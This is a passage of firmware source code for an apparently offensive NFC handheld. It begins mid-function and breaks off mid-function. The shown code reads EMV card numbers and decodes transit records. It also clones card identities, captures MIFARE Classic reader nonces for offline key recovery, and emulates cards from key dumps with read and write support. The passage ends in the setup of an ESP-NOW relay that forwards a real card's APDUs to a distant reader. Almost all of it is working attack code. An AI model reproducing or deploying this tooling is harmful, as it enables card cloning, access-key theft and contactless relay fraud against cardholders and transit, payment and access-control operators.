    Serial.printf("[EMV] AID #%d: no PAN, trying next\n", aid_idx);
    } // end multi-AID loop

    Serial.println("[EMV] No PAN found in any AID");
    return emv;
}

// ---- Calypso / Intercode EN1545 decode (byte-exact from V1 src/nfc_calypso.h) ----
struct CalyBits { const uint8_t* d; int n; int p; };
static uint32_t caly_bget(CalyBits& b, int w) {
  uint32_t v = 0;
  while (w-- > 0 && b.p < b.n) { v = (v << 1) | ((b.d[b.p >> 3] >> (7 - (b.p & 7))) & 1); b.p++; }
  return v;
}
static const char* caly_network(uint32_t nid) {
  switch (nid) { case 0x250901: return "Navigo (IDF)"; case 0x250908: return "KorriGo (Bretagne)";
    case 0x250916: return "Tisseo (Toulouse)"; case 0x250502: return "OuRA (Rhone-Alpes)";
    case 0x250000: return "Pass Pass (Hts-de-Fr)"; case 0x250064: return "TaM (Montpellier)";
    case 0x250912: return "Twisto (Caen)"; case 0x250920: return "Envibus";
    case 0x250921: return "Nouvelle-Aquitaine"; default: return "?"; }
}
static const char* caly_transport(uint8_t t) {
  switch (t) { case 1: return "bus"; case 2: return "coach"; case 3: return "metro"; case 4: return "tram";
    case 5: return "train"; case 6: return "ferry"; case 8: return "parking"; case 9: return "taxi";
    case 11: return "topup"; default: return "transp?"; }
}
// Environment (SFI 0x07): version(6) + bitmap(7) + [NetworkId24, IssuerId8, ValidityEnd14, ...]
static void caly_parse_env(const uint8_t* rec, int len, uint32_t* networkId, uint8_t* ver, uint32_t* validEnd) {
  CalyBits b{ rec, len * 8, 0 };
  *ver = (uint8_t)caly_bget(b, 6);
  uint32_t bm = caly_bget(b, 7);
  static const uint16_t W[7] = { 24, 8, 14, 11, 16, 32, 0 };
  *networkId = 0; *validEnd = 0;
  for (int i = 0; i < 7; i++) { if (!((bm >> i) & 1)) continue;
    uint32_t v = (i == 6) ? 0 : caly_bget(b, W[i]);
    if (i == 0) *networkId = v; else if (i == 2) *validEnd = v; }
}
// Event (SFI 0x08): date(14)+time(11) -> day/minute + EventCode transport.
static bool caly_decode_trip(const uint8_t* rec, int len, uint32_t* day, uint16_t* minute, uint8_t* ec) {
  if (len < 4) return false;
  CalyBits b{ rec, len * 8, 0 };
  uint32_t date = caly_bget(b, 14); uint16_t mn = (uint16_t)caly_bget(b, 11);
  if (date == 0 || date == 0x3FFF) return false;
  *day = date; *minute = mn;
  uint32_t bm = caly_bget(b, 28);
  static const uint16_t EW[28] = { 8,24,8,8,8,8,24,16,16,8,16,16,8,16,16,8,5,240,16,8,16,16,16,16,16,5,16,0 };
  *ec = 0;
  for (int i = 0; i < 28; i++) { if (!((bm >> i) & 1)) continue;
    if (i == 17) { b.p += 240; }
    else if (i == 27) { uint32_t nb = caly_bget(b, 5); static const uint16_t NW[5] = {14,11,1,2,2}; for (int j=0;j<5;j++) if ((nb>>(4-j))&1) caly_bget(b, NW[j]); }
    else { uint32_t v = caly_bget(b, EW[i]); if (i == 2) *ec = (uint8_t)v; } }
  return true;
}
static bool caly_leap(int y) { return (y % 4 == 0 && y % 100 != 0) || (y % 400 == 0); }
static void caly_days_to_date(uint32_t days, int* Y, int* M, int* D) {
  int y = 1997;
  while (true) { uint32_t dy = caly_leap(y) ? 366 : 365; if (days < dy) break; days -= dy; y++; }
  static const int md[12] = {31,28,31,30,31,30,31,31,30,31,30,31};
  int m = 0;
  for (; m < 12; m++) { uint32_t dm = md[m] + ((m == 1 && caly_leap(y)) ? 1 : 0); if (days < dm) break; days -= dm; }
  *Y = y; *M = m + 1; *D = (int)days + 1;
}

// ============================================================================
// ST25R3916 TARGET MODE (card emulation / relay) — ported from V1
// EvilCardputer-v-1-5-9.ino:51383-51498 (nfc_emul_*) + nfc_mfemul.h (mfkey32
// nonce capture). Reuses the reader-side driver's SPI layer (sel/desel/wr/rr/
// cmd/fifo_w/fifo_r/set_tx_len) and the Crypto1 cipher (c1_* / mf_crypto /
// C1_ODD_PARITY) already defined above. Register sequence verified identical to
// V1 (same silicon). Does NOT touch any reader path.
//
// Primitives:
//   emul_start()  -> ISO14443-A passive target with a cloned identity (HW auto
//                    anticollision: UID/ATQA/SAK answered by the chip).
//   emul_poll()   -> one reader frame (0 = nothing within timeout).
//   emul_tx()     -> load-modulated TX with CRC (target response).
//   emul_stop()   -> back to NFC-A initiator default.
//   emul_tx_isodep() -> ISO-DEP response, I-block chaining if > reader FSD.
// ============================================================================

// Load the 15-byte passive-target memory area A (identity the chip uses for the
// HW auto-anticollision). V1 nfc_write_pta_mem.
inline void emul_write_pta_mem(const uint8_t* buf, int len) {
#if defined(BOARD_PAPERMONO)
  bus_w(NFC_PT_A_LOAD, buf, len);
#else
  sel();
  SPI.transfer(NFC_PT_A_LOAD);                   // 0xA0 = load PT memory A
  for (int i = 0; i < len; i++) SPI.transfer(buf[i]);
  desel();
#endif
}

// Enter ISO14443-A passive-target (card emulation) with a cloned identity.
// V1 nfc_emul_start (ino:51391). Register sequence ported from the Flipper Zero
// furi_hal_nfc_iso14443a listener (same ST25R3916 silicon).
inline void emul_start(const uint8_t* uid, int uid_len, uint16_t atqa, uint8_t sak) {
  wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x03);           // en | rx_en | en_fd_auto_efd (field OFF: reader powers us)
  wr(NFC_MODE_DEF, 0x80 | 0x08);                 // targ | om_iso14443a = 0x88
  wr(NFC_PASS_TGT, 0x40 | 0x10 | 0x08 | 0x04);   // fdel2|fdel0|d_ac_ap2p|d_212_424_1r
  wr(NFC_MASK_RX_TMR, 0x02);
  wr(NFC_MASK_IRQ, 0x00);                         // unmask so RXE/EON latch for polling
  wr(NFC_MASK_TIMER, 0x00);
  wr(NFC_MASK_TARGET, 0x00);
  cmd(NFC_CMD_STOP_ALL);
  uint8_t aux = rr(NFC_AUX_DEF) & ~(0x3 << 4);   // 4- vs 7-byte NFCID length
  if (uid_len == 7) aux |= (0x1 << 4);
  wr(NFC_AUX_DEF, aux);
  uint8_t pt[15] = {0};                           // PTA mem: UID[0..len], ATQA@10-11, SAK cascade@12-14
  memcpy(pt, uid, (uid_len > 10 ? 10 : uid_len));
  pt[10] = atqa & 0xFF;
  pt[11] = (atqa >> 8) & 0xFF;
  pt[12] = (uid_len == 4) ? (uint8_t)(sak & ~0x04) : 0x04;  // cascade L1
  pt[13] = sak & ~0x04;                                     // cascade L2
  pt[14] = sak & ~0x04;                                     // cascade L3
  emul_write_pta_mem(pt, 15);
  rr(NFC_IRQ_MAIN); rr(NFC_IRQ_TIMER); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT);  // clear pending
  cmd(NFC_CMD_GOTO_SENSE);                        // 0xCD - arm passive-target logic (Sense/Idle)
}

// Poll for one frame from the external reader. Returns byte count (0 = nothing
// within timeout_ms). tgt_irq (optional) accumulates the target IRQ status bits.
// V1 nfc_emul_poll.
inline int emul_poll(uint8_t* buf, int max_len, int timeout_ms, uint8_t* tgt_irq) {
  unsigned long deadline = millis() + timeout_ms;
  while (millis() < deadline) {
    uint8_t m = rr(NFC_IRQ_MAIN);
    uint8_t tg = rr(NFC_IRQ_TGT);
    if (tgt_irq) *tgt_irq |= tg;
    if (m & 0x10) return fifo_r(buf, max_len);    // RXE = end of receive
    delay(1);
  }
  return 0;
}

inline void emul_stop() {
  cmd(NFC_CMD_STOP_ALL);
  wr(NFC_MODE_DEF, 0x09);                         // back to NFC-A initiator default
  wr(NFC_OP_CTRL, 0x80);
}

// ---- ST25R3916 FeliCa (NFC-F) passive-target emulation helpers ----
inline void emul_write_ptf_mem(const uint8_t* buf, int len) {
#if defined(BOARD_PAPERMONO)
  bus_w(NFC_PT_F_LOAD, buf, len);
#else
  sel();
  SPI.transfer(NFC_PT_F_LOAD);                    // 0xA8 = load PT memory F-config
  for (int i = 0; i < len; i++) SPI.transfer(buf[i]);
  desel();
#endif
}
inline void emul_write_pt_tsn(const uint8_t* buf, int len) {
#if defined(BOARD_PAPERMONO)
  bus_w(NFC_PT_TSN_LOAD, buf, len);
#else
  sel();
  SPI.transfer(NFC_PT_TSN_LOAD);                  // 0xAC = load PT memory TSN random table
  for (int i = 0; i < len; i++) SPI.transfer(buf[i]);
  desel();
#endif
}
// Enter ST25R3916 NFC-F (FeliCa 212 kbps) passive target mode.
// Hardware automatically answers SENSF_REQ (polling) using PT memory F-config.
inline void emul_felica_start(const uint8_t idm[8], const uint8_t pmm[8], uint16_t sc) {
  cmd(NFC_CMD_STOP_ALL);
  cmd(NFC_CMD_SET_DEFAULT);
  wr(NFC_IO_CFG1, 0x07); wr(NFC_IO_CFG2, 0x04); wr(NFC_PT_MOD, 0x0F);
  wr(NFC_ANT_TUNE1, 0x82); wr(NFC_ANT_TUNE2, 0x82);
  wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x03);            // en | rx_en | en_fd_auto_efd (field OFF: reader powers us)
  wr(NFC_MODE_DEF, 0x80 | 0x20 | 0x04);           // targ | om_targ_nfcf | tr_am = 0xA4
  wr(NFC_BIT_RATE, 0x11);                         // 212 kbps TX/RX
  wr(NFC_RX_CONF1, 0x13);                         // 600 kHz LP + 12-80 kHz HP for 212 kbps FeliCa
  wr(0x0C, 0x2D);                                 // RX_CONF2: sqm_dyn | agc_en | agc_m | agc6_3
  wr(0x0D, 0x00); wr(0x0E, 0x00);                 // RX_CONF3/4: full gain
  wr(NFC_TX_DRIVER, 0xF0);                        // 40% load modulation driver (Flipper ST25R3916 listener)
  wr_b(0x0C, 0x54);                               // CORR_CONF1: corr_s6 | corr_s4 | corr_s2
  wr_b(0x0D, 0x00);                               // CORR_CONF2: 424 kbps off
  wr(NFC_MASK_RX_TMR, 0x02);
  cmd(NFC_CMD_STOP_ALL);
  wr(NFC_MASK_IRQ, 0x00); wr(NFC_MASK_TIMER, 0x00); wr(NFC_MASK_TARGET, 0x00);
  wr(NFC_PASS_TGT, 0x20 | 0x08 | 0x01);           // fdel_1 | d_ac_ap2p | d_106_ac_a (d_212_424_1r=0 -> HW auto SENSF_RES)
  uint16_t sys = sc ? sc : 0x88B4;
  uint8_t pt[21] = {0};
  pt[0] = (uint8_t)(sys >> 8);
  pt[1] = (uint8_t)(sys & 0xFF);
  pt[2] = 0x01;                                   // SENSF_RES response code
  memcpy(pt + 3, idm, 8);
  memcpy(pt + 11, pmm, 8);
  pt[19] = 0x00; pt[20] = 0x00;                   // RD: keep 212 kbps (no auto bitrate switch)
  emul_write_ptf_mem(pt, 21);
  static const uint8_t tsn[12] = {0x12,0x34,0x56,0x78,0x9A,0xBC,0xDF,0x21,0x43,0x65,0x87,0xA9};
  emul_write_pt_tsn(tsn, 12);
  rr(NFC_IRQ_MAIN); rr(NFC_IRQ_TIMER); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT);
  cmd(NFC_CMD_GOTO_SENSE);                        // 0xCD - arm FeliCa passive target
}
// Exit FeliCa target mode and re-run open() so all reader registers return to clean defaults.
inline void emul_felica_stop() {
  cmd(NFC_CMD_STOP_ALL);
  wr(NFC_OP_CTRL, 0x80);
  s_opened = false;
  open();
}
// Transmit a raw FeliCa response frame (adds LEN byte and CRC-16, sends via TX_NO_CRC).
inline bool emul_felica_tx(const uint8_t* payload, int payload_len) {
  if (payload_len <= 0 || payload_len > 250) return false;
  uint8_t frame[256];
  frame[0] = (uint8_t)(payload_len + 1);          // LEN includes itself, excludes 2-byte CRC
  memcpy(frame + 1, payload, payload_len);
  uint16_t crc = felica_crc16(frame, payload_len + 1);
  frame[payload_len + 1] = (uint8_t)(crc >> 8);
  frame[payload_len + 2] = (uint8_t)(crc & 0xFF);
  int total = payload_len + 3;
  cmd(NFC_CMD_CLEAR_FIFO);
  fifo_w(frame, total);
  set_tx_len(total);
  rr(NFC_IRQ_MAIN);
  cmd(NFC_CMD_TX_NO_CRC);                         // 0xC5: raw frame (we already put LEN + CRC)
  unsigned long dl = millis() + 25;
  while (millis() < dl) {
    if (rr(NFC_IRQ_MAIN) & 0x08) return true;     // TXE
    delayMicroseconds(50);
  }
  return false;
}
// Fast passive-target poll for FeliCa commands (50 us cadence for tight response timing).
inline int emul_felica_poll(uint8_t* buf, int max_len, int timeout_ms, uint8_t* timer_irq, uint8_t* tgt_irq) {
  unsigned long deadline = millis() + timeout_ms;
  while (millis() < deadline) {
    uint8_t m  = rr(NFC_IRQ_MAIN);
    uint8_t tm = rr(NFC_IRQ_TIMER);
    uint8_t tg = rr(NFC_IRQ_TGT);
    if (timer_irq) *timer_irq |= tm;
    if (tgt_irq)   *tgt_irq   |= tg;
    if (m & 0x10) return fifo_r(buf, max_len);    // RXE
    delayMicroseconds(50);
  }
  return 0;
}

// Load-modulated TX with CRC (target/emulation mode). Waits for TXE. V1 nfc_emul_tx.
inline bool emul_tx(const uint8_t* buf, int len) {
  cmd(NFC_CMD_CLEAR_FIFO);
  fifo_w(buf, len);
  int txbits = len << 3;
  wr(NFC_TX_BYTES1, (txbits >> 8) & 0xFF);
  wr(NFC_TX_BYTES1 + 1, txbits & 0xFF);
  rr(NFC_IRQ_MAIN);                               // clear stale IRQ
  cmd(NFC_CMD_TX_CRC);                            // 0xC4 = transmit with CRC
  unsigned long dl = millis() + 30;
  while (millis() < dl) {
    if (rr(NFC_IRQ_MAIN) & 0x08) return true;     // TXE
    delayMicroseconds(80);
  }
  return false;
}

// Reader FSD (max frame it accepts), parsed from RATS. V1 g_reader_fsd / fsd_from_fsdi.
static int g_reader_fsd = 256;
inline int fsd_from_fsdi(uint8_t fsdi) {
  static const int t[9] = {16, 24, 32, 40, 48, 64, 96, 128, 256};
  return t[fsdi > 8 ? 8 : fsdi];
}

// Send an ISO-DEP response, chaining into several I-blocks when it exceeds the
// reader FSD. bn = reader command block-number bit; cid = CID to echo or -1.
// V1 nfc_emul_tx_isodep.
inline bool emul_tx_isodep(const uint8_t* payload, int len, uint8_t bn, int cid) {
  int hdr = 1 + (cid >= 0 ? 1 : 0);
  int chunk_max = g_reader_fsd - hdr - 2;         // minus PCB(+CID) and CRC
  if (chunk_max < 8) chunk_max = 8;
  if (chunk_max > 250) chunk_max = 250;
  if (len <= chunk_max) {                          // single frame (fast path)
    uint8_t f[256]; int fi = 0;
    f[fi++] = 0x02 | (bn & 1) | (cid >= 0 ? 0x08 : 0);
    if (cid >= 0) f[fi++] = (uint8_t)cid;
    memcpy(f + fi, payload, len); fi += len;
    return emul_tx(f, fi);
  }
  int off = 0, idx = 0;
  while (off < len) {
    int chunk = len - off; if (chunk > chunk_max) chunk = chunk_max;
    bool last = (off + chunk >= len);
    uint8_t curbn = (bn ^ (idx & 1)) & 1;          // toggle per chained block
    uint8_t f[256]; int fi = 0;
    f[fi++] = 0x02 | curbn | (cid >= 0 ? 0x08 : 0) | (last ? 0 : 0x10);  // M=1 while chaining
    if (cid >= 0) f[fi++] = (uint8_t)cid;
    memcpy(f + fi, payload + off, chunk); fi += chunk;
    if (!emul_tx(f, fi)) return false;
    off += chunk; idx++;
    if (last) break;
    uint8_t r[16]; uint8_t irq = 0;                // wait reader R(ACK) before next block
    int rn = emul_poll(r, sizeof(r), 500, &irq);
    if (rn < 1) return false;
  }
  return true;
}

// A generic ISO-DEP ATS for a self-contained emulated tag. V1 defats (TL,T0,TA1,
// TB1 FWI=14, TC1): advertises a ~4.9s FWT so a slow (SPI-driven) response path
// stays inside the reader's FWT budget.
static const uint8_t EMUL_DEFAULT_ATS[5] = {0x05, 0x78, 0x80, 0xE0, 0x00};

// ============================================================================
// MIFARE Classic Crypto1 emulation + reader-nonce capture (mfkey32) — ported
// from V1 src/nfc_mfemul.h. Capture mode needs NO secret key: present an
// identity, answer AUTH with a fixed tag nonce (nt), capture the reader's
// encrypted {nr,ar}. The tuple {uid,block,keytype,nt,nr,ar} is what mfkey32
// recovers the sector key from offline. The full-emulation-from-dump path is
// kept for fidelity but is best-effort (ST25R3916 FDT budget, ~86us).
// ============================================================================

struct MfeDump {
  uint8_t  uid[4];
  uint8_t  sak;
  uint16_t atqa;
  uint8_t  data[64][16];
  uint8_t  keyA[16][6];
  uint8_t  keyB[16][6];
  bool     haveKeyA[16];
  bool     haveKeyB[16];
  bool     loaded;
};
struct MfeNonce {
  uint8_t  block;
  uint8_t  keytype;      // 0x60 (KeyA) or 0x61 (KeyB)
  uint32_t nt;           // tag nonce we presented (plaintext)
  uint32_t nr;           // reader nonce, ENCRYPTED as received
  uint32_t ar;           // reader answer, ENCRYPTED as received
  uint32_t uid;          // card UID (4 bytes, big-endian)
};
#define MFE_MAX_NONCES  24
static MfeDump   g_mfe_dump;
static MfeNonce  g_mfe_nonces[MFE_MAX_NONCES];
static int       g_mfe_ncount = 0;
#define MFE_STATIC_NT   0x01200145UL
struct MfeSession { bool active; uint8_t block; uint8_t keytype; uint32_t nt; };
static MfeSession g_mfe_sess = {false, 0, 0, 0};
enum { MFE_EV_IDLE = 0, MFE_EV_NONCE = 1, MFE_EV_AUTHOK = 2, MFE_EV_READ = 3,
       MFE_EV_WRITE = 4, MFE_EV_HALT = 5, MFE_EV_OTHER = 6 };

// V1 mfe_load_dump_bin (src/nfc_mfemul.h): load a raw 1K MIFARE Classic dump into g_mfe_dump
// for FULL emulation of that identity (no card needed). 1024 bytes = 64 blocks x 16; UID from
// block 0; ATQA 0x0004 / SAK 0x08 (MFC 1K); per-sector keys from the trailer (block s*4+3:
// keyA = bytes 0..5, keyB = bytes 10..15).
static bool mfe_load_dump_bin(const char* path) {
  File f = evilFS().open(path, FILE_READ);
  if (!f) return false;
  int rd = f.read((uint8_t*)g_mfe_dump.data, 1024);
  f.close();
  if (rd < 1024) { g_mfe_dump.loaded = false; return false; }
  memcpy(g_mfe_dump.uid, g_mfe_dump.data[0], 4);
  g_mfe_dump.atqa = 0x0004; g_mfe_dump.sak = 0x08;
  for (int s = 0; s < 16; s++) {
    const uint8_t* tr = g_mfe_dump.data[s * 4 + 3];
    memcpy(g_mfe_dump.keyA[s], tr, 6); memcpy(g_mfe_dump.keyB[s], tr + 10, 6);
    g_mfe_dump.haveKeyA[s] = true; g_mfe_dump.haveKeyB[s] = true;
  }
  g_mfe_dump.loaded = true; return true;
}

// Plaintext frame, standard hardware odd-parity, no CRC (the tag nonce). V1 mfe_tx_plain.
inline void mfe_tx_plain(const uint8_t* buf, int len) {
  cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_ISO14443A, rr(NFC_ISO14443A) & ~0xC0);   // std parity, CRC skipped via cmd
  fifo_w(buf, len);
  int bits = len << 3;
  wr(NFC_TX_BYTES1, (bits >> 8) & 0xFF);
  wr(NFC_TX_BYTES1 + 1, bits & 0xFF);
  rr(NFC_IRQ_MAIN);
  cmd(NFC_CMD_TX_NO_CRC);
}

// Encrypted frame: XOR plaintext with keystream, Crypto1 parity, 9-bit pack,
// no_tx_par + no CRC. Advances mf_crypto. V1 mfe_tx_enc.
inline void mfe_tx_enc(const uint8_t* plain, int len) {
  uint8_t enc[24], par[24];
  if (len > 24) len = 24;
  for (int i = 0; i < len; i++) {
    uint8_t ks = c1_byte(mf_crypto, 0, false);
    enc[i] = ks ^ plain[i];
    par[i] = (c1_filter(mf_crypto.odd) ^ C1_ODD_PARITY[plain[i]]) & 1;
  }
  uint8_t packed[28];
  int bits = c1_pack_with_parity(enc, par, len, packed);
  int nb = (bits + 7) / 8;
  cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_ISO14443A, rr(NFC_ISO14443A) | 0xC0);    // no_tx_par + no_rx_par
  fifo_w(packed, nb);
  wr(NFC_TX_BYTES1, (bits >> 8) & 0xFF);
  wr(NFC_TX_BYTES1 + 1, bits & 0xFF);
  rr(NFC_IRQ_MAIN);
  cmd(NFC_CMD_TX_NO_CRC);
}

// Receive one raw frame under no_rx_par: FIFO holds D7..D0 P D7..D0 P ...
// Returns 8-bit data byte count (parity bits stripped). V1 mfe_rx_raw.
inline int mfe_rx_raw(uint8_t* out, int maxbytes, int timeout_ms) {
  unsigned long dl = millis() + timeout_ms;
  int n = 0;
  while (millis() < dl) {
    if (rr(NFC_IRQ_MAIN) & 0x10) { n = rr(NFC_FIFO_STA1); break; }   // RXE
    delayMicroseconds(50);
  }
  if (n <= 0) return 0;
  uint8_t raw[40];
  int rl = fifo_r(raw, n > 40 ? 40 : n);
  int bit = 0, cnt = 0;
  while (bit + 8 <= rl * 8 && cnt < maxbytes) {
    uint8_t v = 0;
    for (int b = 0; b < 8; b++) {
      int by = (bit + b) / 8, bi = (bit + b) % 8;
      if (raw[by] & (1 << bi)) v |= (1 << b);
    }
    out[cnt++] = v;
    bit += 9;                                       // skip the parity bit
  }
  return cnt;
}

inline void mfe_begin(const uint8_t* uid, int uid_len, uint16_t atqa, uint8_t sak) {
  g_mfe_ncount = 0;
  g_mfe_sess.active = false;
  emul_start(uid, uid_len, atqa, sak);
}
inline void mfe_end() { emul_stop(); }

inline const uint8_t* mfe_key_for(const MfeDump* d, uint8_t block, uint8_t keytype) {
  if (!d || !d->loaded) return NULL;
  int sector = block / 4;
  if (sector < 0 || sector > 15) return NULL;
  if (keytype == 0x60) return d->haveKeyA[sector] ? d->keyA[sector] : NULL;
  else                 return d->haveKeyB[sector] ? d->keyB[sector] : NULL;
}

// Service a single reader command. `capture_only` forces nonce-capture mode even
// with a dump loaded. `dump` may be NULL. Returns an MFE_EV_* code. V1 mfe_service_once.
inline int mfe_service_once(const MfeDump* dump, bool capture_only) {
  uint8_t buf[64]; uint8_t tgt = 0;
  int n = emul_poll(buf, sizeof(buf), 60, &tgt);
  if (n <= 0) return MFE_EV_IDLE;

  // ---- AUTH: 0x60 (KeyA) / 0x61 (KeyB) + block ----
  if ((buf[0] == 0x60 || buf[0] == 0x61) && n >= 2) {
    uint8_t keytype = buf[0];
    uint8_t block   = buf[1];
    uint32_t nt = MFE_STATIC_NT;

    uint8_t ntb[4] = { (uint8_t)(nt >> 24), (uint8_t)(nt >> 16),
                       (uint8_t)(nt >> 8),  (uint8_t)nt };
    mfe_tx_plain(ntb, 4);                           // answer nt ASAP (plaintext, std parity)

    wr(NFC_ISO14443A, rr(NFC_ISO14443A) | 0xC0);    // no_rx_par
    uint8_t na[10];
    int m = mfe_rx_raw(na, 8, 40);
    if (m < 8) return MFE_EV_NONCE;                 // AUTH seen but nr/ar incomplete

    uint32_t nr = ((uint32_t)na[0] << 24) | ((uint32_t)na[1] << 16) |
                  ((uint32_t)na[2] << 8) | na[3];
    uint32_t ar = ((uint32_t)na[4] << 24) | ((uint32_t)na[5] << 16) |
                  ((uint32_t)na[6] << 8) | na[7];
    uint32_t cuid = ((uint32_t)g_mfe_dump.uid[0] << 24) | ((uint32_t)g_mfe_dump.uid[1] << 16) |
                    ((uint32_t)g_mfe_dump.uid[2] << 8) | g_mfe_dump.uid[3];

    bool dup = false;
    for (int i = 0; i < g_mfe_ncount; i++)
      if (g_mfe_nonces[i].nr == nr && g_mfe_nonces[i].ar == ar &&
          g_mfe_nonces[i].block == block && g_mfe_nonces[i].keytype == keytype) { dup = true; break; }
    if (!dup && g_mfe_ncount < MFE_MAX_NONCES) {
      MfeNonce& e = g_mfe_nonces[g_mfe_ncount++];
      e.block = block; e.keytype = keytype;
      e.nt = nt; e.nr = nr; e.ar = ar; e.uid = cuid;
    }

    // ---- Full emulation: complete the handshake if we hold the key ----
    const uint8_t* key = capture_only ? NULL : mfe_key_for(dump, block, keytype);
    if (key) {
      uint64_t k64 = 0;
      for (int i = 0; i < 6; i++) k64 = (k64 << 8) | key[i];
      c1_init(mf_crypto, k64);
      c1_word(mf_crypto, cuid ^ nt, false);
      for (int i = 0; i < 4; i++) c1_byte(mf_crypto, na[i], true);   // absorb reader nr
      uint32_t ar_nt = c1_prng_successor(nt, 32);
      bool ok = true;
      for (int i = 0; i < 4; i++) {
        ar_nt = c1_prng_successor(ar_nt, 8);
        uint8_t expect = ar_nt & 0xFF;
        uint8_t ks = c1_byte(mf_crypto, 0, false);
        uint8_t got = ks ^ na[4 + i];
        if (got != expect) ok = false;
      }
      if (ok) {
        uint32_t at_nt = c1_prng_successor(nt, 64);
        uint8_t atb[4], atp[4];
        for (int i = 0; i < 4; i++) {
          at_nt = c1_prng_successor(at_nt, 8);
          uint8_t b = at_nt & 0xFF;
          atb[i] = c1_byte(mf_crypto, 0, false) ^ b;
          atp[i] = (c1_filter(mf_crypto.odd) ^ C1_ODD_PARITY[b]) & 1;
        }
        uint8_t packed[6];
        int bits = c1_pack_with_parity(atb, atp, 4, packed);
        int nb = (bits + 7) / 8;
        cmd(NFC_CMD_CLEAR_FIFO);
        wr(NFC_ISO14443A, rr(NFC_ISO14443A) | 0xC0);
        fifo_w(packed, nb);
        wr(NFC_TX_BYTES1, (bits >> 8) & 0xFF);
        wr(NFC_TX_BYTES1 + 1, bits & 0xFF);
        rr(NFC_IRQ_MAIN);
        cmd(NFC_CMD_TX_NO_CRC);
        g_mfe_sess.active = true; g_mfe_sess.block = block;
        g_mfe_sess.keytype = keytype; g_mfe_sess.nt = nt;
        return MFE_EV_AUTHOK;
      }
    }
    return MFE_EV_NONCE;
  }

  // ---- Encrypted commands after auth (full-emulation mode) ----
  if (g_mfe_sess.active && dump && dump->loaded) {
    uint8_t enc[8]; int ec = 0, bit = 0;
    while (bit + 8 <= n * 8 && ec < 8) {
      uint8_t v = 0;
      for (int b = 0; b < 8; b++) { int by = (bit + b) / 8, bi = (bit + b) % 8; if (buf[by] & (1 << bi)) v |= (1 << b); }
      enc[ec++] = v; bit += 9;
    }
    if (ec >= 2) {
      uint8_t c0 = c1_byte(mf_crypto, 0, false) ^ enc[0];
      uint8_t c1 = c1_byte(mf_crypto, 0, false) ^ enc[1];
      c1_byte(mf_crypto, 0, false); c1_byte(mf_crypto, 0, false);    // keep keystream in sync (CRC)
      if (c0 == 0x30) {                              // READ block c1
        uint8_t resp[18];
        int blk = c1 & 0x3F;
        memcpy(resp, dump->data[blk], 16);
        uint16_t crc = c1_iso14443a_crc(resp, 16);
        resp[16] = crc & 0xFF; resp[17] = (crc >> 8) & 0xFF;
        mfe_tx_enc(resp, 18);
        return MFE_EV_READ;
      }
      if (c0 == 0xA0) {                              // WRITE block c1: ACK then data
        uint8_t ack = 0x0A;
        uint8_t ks = 0; for (int i = 0; i < 4; i++) ks |= (c1_bit(mf_crypto, 0, false) & 1) << i;
        uint8_t enca = (ks ^ ack) & 0x0F;
        cmd(NFC_CMD_CLEAR_FIFO);
        wr(NFC_ISO14443A, rr(NFC_ISO14443A) | 0xC0);
        fifo_w(&enca, 1);
        wr(NFC_TX_BYTES1, 0); wr(NFC_TX_BYTES1 + 1, 4);              // 4 bits
        rr(NFC_IRQ_MAIN); cmd(NFC_CMD_TX_NO_CRC);
        uint8_t wn[24];
        int wm = mfe_rx_raw(wn, 18, 40);
        if (wm >= 16) {
          int blk = c1 & 0x3F;
          for (int i = 0; i < 16; i++) {
            uint8_t k = c1_byte(mf_crypto, 0, false);
            g_mfe_dump.data[blk][i] = k ^ wn[i];
          }
        }
        return MFE_EV_WRITE;
      }
    }
    return MFE_EV_OTHER;
  }

  if (buf[0] == 0x50) { g_mfe_sess.active = false; return MFE_EV_HALT; }
  return MFE_EV_OTHER;
}

// ============================================================================
// ESP-NOW A<->B APDU RELAY (jalon 3) — faithful mirror of V1 ino:51510-51921.
// Relay works at the APDU layer: emulator B strips the reader's I-block PCB, ships
// the raw APDU to reader-unit A over ESP-NOW; A re-wraps it for the real card (its
// own block numbering) and ships the APDU response back; B re-wraps it in an
// I-block for the reader. Half-duplex: one APDU in flight. The ESP-NOW transport
// rides the WiFi STA stack through the V2 RadioArbiter (rly_begin acquires WIFI).
// ============================================================================

#ifndef RLY_DEBUG
#define RLY_DEBUG 0            // V1 ino:49319
#endif

// ---- ESP-NOW transport (broadcast, fragmented, half-duplex). V1 ino:51511. ----
#define RLY_MAGIC   0x5A
#define RLY_CHAN    1
#define RLY_CHUNK   230
#define RLY_T_IDENT 1     // A -> B : cloned card identity (UID/ATQA/SAK/ATS)
#define RLY_T_REQ   2     // B -> A : APDU command from the external reader
#define RLY_T_RESP  3     // A -> B : APDU response from the real card

static uint8_t rly_bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
static bool    rly_up = false;

static volatile bool rly_ident_ready = false;
static uint8_t  rly_uid[10]; static uint8_t rly_uid_len = 0;
static uint16_t rly_atqa = 0; static uint8_t rly_sak = 0;
static uint8_t  rly_ats[64]; static volatile int rly_ats_len = 0;

static uint8_t  rly_req[600];  static volatile int rly_req_len = 0;  static volatile uint8_t rly_req_seq = 0;  static volatile bool rly_req_ready = false;
static uint8_t  rly_resp[1024]; static volatile int rly_resp_len = 0; static volatile uint8_t rly_resp_seq = 0; static volatile bool rly_resp_ready = false;

// reassembly scratch (single message in flight thanks to half-duplex). V1 ino:51529.
static uint8_t rly_asm[1024]; static int rly_asm_len = 0;
static uint8_t rly_asm_type = 0xFF, rly_asm_seq = 0xFF, rly_asm_total = 0;
static uint32_t rly_asm_mask = 0;   // bitmask of received fragment indices (dup-safe)

// RTT instrumentation (vs the reader RRP/FWT budget). V1 ino:275.
static volatile unsigned long g_last_rtt = 0, g_max_rtt = 0, g_sum_rtt = 0;
static volatile int g_rtt_n = 0;

// ESP-NOW recv callback. V1 rly_on_recv (ino:51534); the V2 core's esp_now
// callback takes esp_now_recv_info_t* (vs V1's bare mac*), the body is byte-exact.
inline void rly_on_recv(const esp_now_recv_info_t* info, const uint8_t* data, int len) {
  (void)info;
  if (len < 6 || data[0] != RLY_MAGIC) return;
  uint8_t type = data[1], seq = data[2], fidx = data[3], ftot = data[4], plen = data[5];
  if (6 + (int)plen > len) return;
  if (seq != rly_asm_seq || type != rly_asm_type) {   // start of a new message
    rly_asm_seq = seq; rly_asm_type = type; rly_asm_len = 0; rly_asm_mask = 0; rly_asm_total = ftot;
  }
